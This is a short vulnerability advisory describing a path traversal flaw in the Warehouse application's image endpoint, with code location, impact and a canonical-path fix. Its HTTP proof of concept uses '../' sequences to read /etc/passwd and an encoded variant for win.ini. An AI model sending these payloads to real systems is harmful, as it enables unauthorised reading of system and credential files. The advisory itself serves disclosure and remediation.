# Warehouse — Path Traversal File Read (WH-VULN-004)

| Field | Value |
|-------|-------|
| Vendor | yeqifu |
| Product | Warehouse |
| Version | 0.0.1-SNAPSHOT |
| Type | Path Traversal |
| CWE | CWE-22 |
| Auth | Any logged-in user |

## Summary

`GET /file/showImageByPath?path=` builds `new File(UPLOAD_PATH, path)` with no canonical-path check. `..` escapes the upload root.

## Code

`AppFileUtils.createResponseEntity` — `new File(UPLOAD_PATH, path)`.  
Default upload root from `file.properties` (lab often maps to a local dir).

## PoC

```http
GET /file/showImageByPath?path=../../../etc/passwd HTTP/1.1
Host: TARGET
Cookie: JSESSIONID=VALID_SESSION
Accept: */*
Connection: close


```

Expected: file bytes in the response when the path is readable.  
Windows example: `path=..%2F..%2F..%2Fwindows%2Fwin.ini`

## Impact

Read files the JVM can open (configs, creds, sources).

## Fix

`getCanonicalPath()` and require prefix under upload root. Reject `..`.

## References

- `POC_VERIFICATION_REPORT.md` §4

## Evidence (auto-captured)

![WH-VULN-004-path-traversal.png](./screenshots/WH-VULN-004-path-traversal.png)
